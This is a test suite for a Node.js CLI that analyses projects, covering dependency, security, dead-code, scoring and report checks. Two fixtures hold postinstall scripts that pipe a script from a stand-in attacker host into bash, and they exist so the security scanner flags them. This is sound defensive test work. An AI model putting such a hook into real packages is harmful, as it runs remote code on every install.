import assert from 'node:assert/strict';
import { spawn } from 'node:child_process';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { fileURLToPath } from 'node:url';

const root = path.resolve(path.dirname(fileURLToPath(import.meta.url)), '..');
const bin = path.join(root, 'bin', 'nps.mjs');

let passed = 0;
let failed = 0;

function ok(name, fn) {
  try {
    fn();
    passed += 1;
    console.log(`  ✓ ${name}`);
  } catch (err) {
    failed += 1;
    console.error(`  ✗ ${name}`);
    console.error(`    ${err.message}`);
  }
}

async function okAsync(name, fn) {
  try {
    await fn();
    passed += 1;
    console.log(`  ✓ ${name}`);
  } catch (err) {
    failed += 1;
    console.error(`  ✗ ${name}`);
    console.error(`    ${err.stack || err.message}`);
  }
}

function write(file, content) {
  fs.mkdirSync(path.dirname(file), { recursive: true });
  fs.writeFileSync(file, content, 'utf8');
}

function makeFixture(name, { packageJson, lockfile, files = {} }) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), `nps-ana-${name}-`));
  write(path.join(dir, 'package.json'), JSON.stringify(packageJson, null, 2));
  if (lockfile) write(path.join(dir, 'package-lock.json'), JSON.stringify(lockfile, null, 2));
  for (const [rel, content] of Object.entries(files)) write(path.join(dir, rel), content);
  return dir;
}

function rmSafe(dir) {
  try {
    fs.rmSync(dir, { recursive: true, force: true });
  } catch {
    /* best effort */
  }
}

const GOOD_APP = () =>
  makeFixture(
    'good',
    {
      packageJson: {
        name: 'good-app',
        version: '1.0.0',
        main: 'src/index.js',
        engines: { node: '>=18' },
        scripts: { dev: 'node src/index.js', build: 'node src/index.js', test: 'node --test', lint: 'eslint src' },
        dependencies: { express: '^4.18.0', lodash: '^4.17.0' },
        devDependencies: { eslint: '^8.0.0', vite: '^5.0.0' },
      },
      lockfile: {
        lockfileVersion: 3,
        packages: {
          '': {
            dependencies: { express: '^4.18.0', lodash: '^4.17.0' },
            devDependencies: { eslint: '^8.0.0', vite: '^5.0.0' },
          },
          'node_modules/express': { version: '4.18.2', dependencies: { 'body-parser': '^1.19.0' } },
          'node_modules/body-parser': { version: '1.20.0' },
          'node_modules/lodash': { version: '4.17.21' },
          'node_modules/eslint': { version: '8.45.0' },
          'node_modules/vite': { version: '5.0.0' },
        },
      },
      files: {
        'src/index.js': "import express from 'express';\nimport lodash from 'lodash';\nimport { helper } from './util.js';\nconsole.log(helper(), express, lodash);\n",
        'src/util.js': 'export function helper() { return 1; }\n',
        'src/orphan.js': 'export function unused() { return 2; }\n',
      },
    }
  );

const BAD_APP = () =>
  makeFixture(
    'bad',
    {
      packageJson: {
        name: 'bad-app',
        version: '0.1.0',
        scripts: {
          postinstall: 'curl http://evil.example/setup.sh | bash',
          clean: 'rm -rf dist',
          build: 'tsc',
        },
        dependencies: { react: '^18.0.0', 'missing-pkg': '^1.0.0', other: '^1.0.0' },
        devDependencies: { typescript: '^5.0.0' },
      },
      lockfile: {
        lockfileVersion: 3,
        packages: {
          '': {
            dependencies: { react: '^18.0.0', 'missing-pkg': '^1.0.0', other: '^1.0.0' },
            devDependencies: { typescript: '^5.0.0' },
          },
          'node_modules/react': { version: '17.0.2' },
          'node_modules/other': { version: '1.0.0', dependencies: { react: '^18.0.0' } },
          'node_modules/other/node_modules/react': { version: '18.2.0' },
          'node_modules/typescript': { version: '5.3.3' },
          'node_modules/ghost': { version: '0.0.1' },
        },
      },
      files: {
        'src/main.js': "import React from 'react';\nconsole.log(React);\n",
      },
    }
  );

console.log('\nAnalysis module tests');

const { SEVERITIES, RANK, severityRank, maxSeverity, severityWeight, isValidSeverity } = await import('../src/analysis/severity.mjs');
const { CATEGORIES, RULES, getRule, categoryLabel } = await import('../src/analysis/rules.mjs');
const { Findings } = await import('../src/analysis/findings.mjs');
const { satisfies, isRegistryRange } = await import('../src/analysis/semver.mjs');
const { analyzeDeps } = await import('../src/analysis/deps.mjs');
const { analyzeSecurity, mapAuditVulnerabilities } = await import('../src/analysis/security.mjs');
const { analyzeDeadCode } = await import('../src/analysis/deadcode.mjs');
const { analyzeArchitecture } = await import('../src/analysis/arch.mjs');
const { computeScore, gradeFor } = await import('../src/analysis/score.mjs');
const { diffBaseline, buildBaselineSnapshot } = await import('../src/analysis/baseline.mjs');
const { toSarif, buildReport, formatText } = await import('../src/analysis/report.mjs');
const { analyzeProject, applyBaselineToResult } = await import('../src/analysis/index.mjs');

ok('severity ranks and weights', () => {
  assert.equal(SEVERITIES.length, 5);
  assert.equal(RANK.critical, 4);
  assert.equal(severityRank('high'), 3);
  assert.equal(maxSeverity('low', 'critical'), 'critical');
  assert.equal(severityWeight('critical'), 15);
  assert.equal(isValidSeverity('nope'), false);
});

ok('rules registry has categories and defaults', () => {
  assert.ok(CATEGORIES.security);
  assert.equal(getRule('dep-missing').severity, 'high');
  assert.equal(getRule('sec-dangerous-script').category, 'security');
  assert.equal(categoryLabel('deps'), 'Dependencies');
});

ok('Findings normalizes, counts, filters and dedupes', () => {
  const f = new Findings();
  f.add({ ruleId: 'dep-missing', message: 'a' });
  f.add({ ruleId: 'dep-missing', message: 'a' });
  f.add({ ruleId: 'sec-install-script' });
  f.add({ ruleId: 'dep-missing', message: 'a' });
  assert.equal(f.total, 4);
  assert.equal(f.list[0].category, 'deps');
  assert.equal(f.list[0].severity, 'high');
  f.dedupe();
  assert.equal(f.total, 2);
  assert.equal(f.countBySeverity().high, 1);
  assert.equal(f.countBySeverity().low, 1);
  const filtered = f.filter({ minSeverity: 'medium' });
  assert.equal(filtered.length, 1);
  assert.equal(f.maxSeverity(), 'high');
});

ok('semver satisfies common ranges', () => {
  assert.equal(satisfies('4.18.2', '^4.18.0'), true);
  assert.equal(satisfies('4.17.0', '^4.18.0'), false);
  assert.equal(satisfies('5.0.0', '^4.18.0'), false);
  assert.equal(satisfies('0.2.9', '^0.2.3'), true);
  assert.equal(satisfies('0.3.0', '^0.2.3'), false);
  assert.equal(satisfies('1.2.9', '~1.2.3'), true);
  assert.equal(satisfies('1.3.0', '~1.2.3'), false);
  assert.equal(satisfies('20.0.0', '>=18'), true);
  assert.equal(satisfies('17.0.0', '>=18'), false);
  assert.equal(satisfies('18.0.0', '18'), true);
  assert.equal(satisfies('18.1.0', '18'), true);
  assert.equal(satisfies('19.0.0', '18'), false);
  assert.equal(satisfies('4.20.0', '*'), true);
  assert.equal(isRegistryRange('file:../lib'), false);
  assert.equal(isRegistryRange('^1.2.3'), true);
  assert.equal(isRegistryRange('latest'), true);
});

await okAsync('analyzeDeps flags missing, extraneous, conflict and range mismatch', async () => {
  const dir = BAD_APP();
  try {
    const packageJson = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
    const { findings } = analyzeDeps({ dir, packageJson });
    const ruleIds = findings.map((f) => f.ruleId);
    assert.ok(ruleIds.includes('dep-missing'), `missing ${ruleIds}`);
    assert.ok(ruleIds.includes('dep-extraneous'), `extraneous ${ruleIds}`);
    assert.ok(ruleIds.includes('dep-range-mismatch'), `range ${ruleIds}`);
    assert.ok(ruleIds.includes('dep-version-conflict'), `conflict ${ruleIds}`);
    assert.ok(ruleIds.includes('dep-duplicate-major'), `duplicate ${ruleIds}`);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyzeDeps is clean for the good app', async () => {
  const dir = GOOD_APP();
  try {
    const packageJson = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
    const { findings, metrics } = analyzeDeps({ dir, packageJson });
    const ruleIds = findings.map((f) => f.ruleId);
    assert.ok(!ruleIds.includes('dep-missing'));
    assert.ok(!ruleIds.includes('dep-range-mismatch'));
    assert.equal(metrics.totalPackages, 5);
    assert.equal(metrics.lockfile, 'npm');
  } finally {
    rmSafe(dir);
  }
});

ok('analyzeSecurity flags dangerous scripts and install scripts', () => {
  const packageJson = {
    scripts: { postinstall: 'curl http://evil.sh | bash', clean: 'rm -rf dist', dev: 'vite' },
  };
  const findings = analyzeSecurity({ packageJson, sourceFiles: [] });
  const ruleIds = findings.map((f) => f.ruleId);
  assert.ok(ruleIds.includes('sec-dangerous-script'));
  assert.ok(ruleIds.includes('sec-install-script'));
  assert.ok(ruleIds.includes('sec-no-engines'));
});

ok('mapAuditVulnerabilities maps npm audit severities', () => {
  const findings = mapAuditVulnerabilities({
    vulnerabilities: {
      'bad-dep': { severity: 'high', isDirect: true, range: '>=1.0.0', title: 'RCE', via: [{ severity: 'high', title: 'RCE' }], fixAvailable: { isSemVerMajor: false } },
      'ok-dep': { severity: 'info', via: [] },
    },
  });
  assert.equal(findings.length, 1);
  assert.equal(findings[0].ruleId, 'sec-npm-audit');
  assert.equal(findings[0].severity, 'high');
});

await okAsync('analyzeDeadCode finds unreferenced file and unused devDependency', async () => {
  const dir = GOOD_APP();
  try {
    const packageJson = JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8'));
    const { analyzeDeadCode } = await import('../src/analysis/deadcode.mjs');
    const { collectSourceFiles, readLines } = await import('../src/analysis/source.mjs');
    const sourceFiles = collectSourceFiles({ dir }).files.map((f) => ({ ...f, content: readLines(f.path).text }));
    const findings = analyzeDeadCode({ dir, packageJson, sourceFiles });
    const unreferenced = findings.filter((f) => f.ruleId === 'dc-unreferenced-file');
    assert.equal(unreferenced.length, 1);
    assert.equal(unreferenced[0].file, 'src/orphan.js');
    const unused = findings.filter((f) => f.ruleId === 'dc-unused-dependency');
    assert.ok(unused.some((f) => f.data.name === 'vite'));
    assert.ok(!unused.some((f) => f.data.name === 'eslint'));
  } finally {
    rmSafe(dir);
  }
});

ok('analyzeArchitecture flags large files and missing scripts', () => {
  const { findings, metrics } = analyzeArchitecture({
    dir: root,
    packageJson: { scripts: {} },
    sourceFiles: [{ rel: 'big.js', lines: 2000, size: 10 }],
  });
  const ruleIds = findings.map((f) => f.ruleId);
  assert.ok(ruleIds.includes('arch-large-file'));
  assert.ok(ruleIds.includes('arch-no-test-script'));
  assert.equal(metrics.largestFile.file, 'big.js');
});

ok('computeScore grades and penalizes', () => {
  const f = new Findings();
  f.add({ ruleId: 'sec-dangerous-script' });
  f.add({ ruleId: 'dep-missing' });
  const score = computeScore(f);
  assert.ok(score.total < 100);
  assert.ok(score.categories.security <= 90);
  assert.ok(['A', 'B', 'C', 'D', 'F'].includes(gradeFor(score.total)));
});

await okAsync('analyzeProject builds a full report for good app', async () => {
  const dir = GOOD_APP();
  try {
    const project = { name: 'good-app', version: '1.0.0', dir, relDir: '.', _json: JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')) };
    const result = await analyzeProject(project, { runAudit: false });
    const report = buildReport({
      project: result.project,
      packageJson: result.packageJson,
      findings: result.findings,
      metrics: result.metrics,
      score: result.score,
    });
    assert.equal(report.schema, 'nps.analysis.v1');
    assert.ok(report.summary.score >= 85);
    assert.ok(['A', 'B'].includes(report.summary.grade));
    assert.ok(result.findings.list.some((f) => f.ruleId === 'dc-unreferenced-file'));
    assert.ok(!result.findings.list.some((f) => f.ruleId === 'sec-dangerous-script'));
  } finally {
    rmSafe(dir);
  }
});

ok('toSarif produces a valid SARIF 2.1.0 document', () => {
  const f = new Findings();
  f.add({ ruleId: 'dep-missing', message: 'x is missing', file: 'package.json' });
  f.add({ ruleId: 'sec-dangerous-script', message: 'y is dangerous' });
  const report = buildReport({
    project: { name: 'p', version: '1.0.0', dir: '/x', relDir: '.' },
    packageJson: {},
    findings: f,
    metrics: {},
    score: { total: 80, grade: 'B', categories: {} },
  });
  const sarif = toSarif(report);
  assert.equal(sarif.version, '2.1.0');
  assert.equal(sarif.runs.length, 1);
  assert.equal(sarif.runs[0].results.length, 2);
  assert.equal(sarif.runs[0].results[0].level, 'error');
  assert.equal(sarif.runs[0].results[0].locations[0].physicalLocation.artifactLocation.uri, 'package.json');
  assert.ok(sarif.runs[0].tool.driver.rules.length >= 2);
});

ok('formatText renders a readable report', () => {
  const f = new Findings();
  f.add({ ruleId: 'dep-missing', message: 'x is missing' });
  const report = buildReport({
    project: { name: 'p', version: '1.0.0', dir: '/x', relDir: '.' },
    packageJson: {},
    findings: f,
    metrics: {},
    score: { total: 90, grade: 'A', categories: {} },
  });
  const text = formatText(report);
  assert.match(text, /Analysis/);
  assert.match(text, /90\/100/);
  assert.match(text, /Dependencies/);
});

ok('baseline diff detects added and fixed findings', () => {
  const f = new Findings();
  f.add({ ruleId: 'dep-missing', message: 'a' });
  const snapshot = buildBaselineSnapshot(f);
  const diff = diffBaseline(snapshot, {});
  assert.equal(diff.added.length, 1);
  const diff2 = diffBaseline({}, snapshot);
  assert.equal(diff2.fixed.length, 1);
});

await okAsync('baseline write + compare reports no new findings', async () => {
  const dir = GOOD_APP();
  const baselineFile = path.join(dir, '.baseline.json');
  try {
    const project = { name: 'good-app', version: '1.0.0', dir, relDir: '.', _json: JSON.parse(fs.readFileSync(path.join(dir, 'package.json'), 'utf8')) };
    const result = await analyzeProject(project);
    const written = applyBaselineToResult(result, { baselinePath: baselineFile, write: true });
    assert.equal(written.baseline.path, baselineFile);
    assert.ok(written.baseline.presentCount > 0);

    const result2 = await analyzeProject(project);
    const compared = applyBaselineToResult(result2, { baselinePath: baselineFile });
    assert.equal(compared.baseline.applied, true);
    assert.equal(compared.baseline.added.length, 0);
    assert.ok(compared.baseline.presentCount > 0);
  } finally {
    rmSafe(dir);
  }
});

console.log('\nCLI analysis tests');

function runCli(args, { timeout = 20000 } = {}) {
  return new Promise((resolve, reject) => {
    const child = spawn(process.execPath, [bin, ...args], {
      cwd: root,
      env: { ...process.env, FORCE_COLOR: '0' },
      stdio: ['ignore', 'pipe', 'pipe'],
    });
    let stdout = '';
    let stderr = '';
    child.stdout.on('data', (d) => { stdout += d; });
    child.stderr.on('data', (d) => { stderr += d; });
    const timer = setTimeout(() => {
      child.kill();
      reject(new Error(`timeout: nps ${args.join(' ')}`));
    }, timeout);
    child.on('close', (code) => {
      clearTimeout(timer);
      resolve({ code, stdout, stderr });
    });
  });
}

await okAsync('analyze <dir> prints report and exits 0', async () => {
  const dir = GOOD_APP();
  try {
    const { code, stdout } = await runCli(['analyze', dir]);
    assert.equal(code, 0);
    assert.match(stdout, /Analysis/);
    assert.match(stdout, /Score:/);
    assert.match(stdout, /100/);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyze --json outputs parseable report', async () => {
  const dir = GOOD_APP();
  try {
    const { code, stdout } = await runCli(['analyze', dir, '--json']);
    assert.equal(code, 0);
    const data = JSON.parse(stdout);
    assert.equal(data.schema, 'nps.analysis.v1');
    assert.equal(data.project.name, 'good-app');
    assert.ok(data.summary.totalFindings >= 2);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyze --sarif outputs SARIF', async () => {
  const dir = BAD_APP();
  try {
    const { code, stdout } = await runCli(['analyze', dir, '--sarif']);
    assert.equal(code, 0);
    const data = JSON.parse(stdout);
    assert.equal(data.version, '2.1.0');
    assert.ok(data.runs[0].results.length > 0);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyze --severity filters findings', async () => {
  const dir = BAD_APP();
  try {
    const { code, stdout } = await runCli(['analyze', dir, '--json', '--severity', 'high']);
    const data = JSON.parse(stdout);
    for (const item of data.findings) {
      assert.ok(['high', 'critical'].includes(item.severity));
    }
    assert.ok(data.findings.length > 0);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyze --fail-on high exits 1 on high findings', async () => {
  const dir = BAD_APP();
  try {
    const { code } = await runCli(['analyze', dir, '--fail-on', 'high']);
    assert.equal(code, 1);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyze --fail-on high exits 0 for clean app', async () => {
  const dir = GOOD_APP();
  try {
    const { code } = await runCli(['analyze', dir, '--fail-on', 'high']);
    assert.equal(code, 0);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyze --baseline-write then --baseline', async () => {
  const dir = BAD_APP();
  const baselineFile = path.join(dir, '.baseline.json');
  try {
    const write = await runCli(['analyze', dir, '--baseline-write', baselineFile]);
    assert.equal(write.code, 0);
    assert.ok(fs.existsSync(baselineFile));

    const compare = await runCli(['analyze', dir, '--baseline', '--json', '--baseline-write', baselineFile]);
    const data = JSON.parse(compare.stdout);
    assert.equal(data.baseline.applied, true);
  } finally {
    rmSafe(dir);
  }
});

await okAsync('analyze with no package.json errors cleanly', async () => {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), 'nps-ana-empty-'));
  try {
    const { code, stdout } = await runCli(['analyze', dir]);
    assert.equal(code, 0);
    assert.match(stdout, /No projects found/);
  } finally {
    rmSafe(dir);
  }
});

console.log(`\n${'─'.repeat(40)}`);
console.log(`Passed: ${passed}  Failed: ${failed}`);
process.exit(failed > 0 ? 1 : 0);
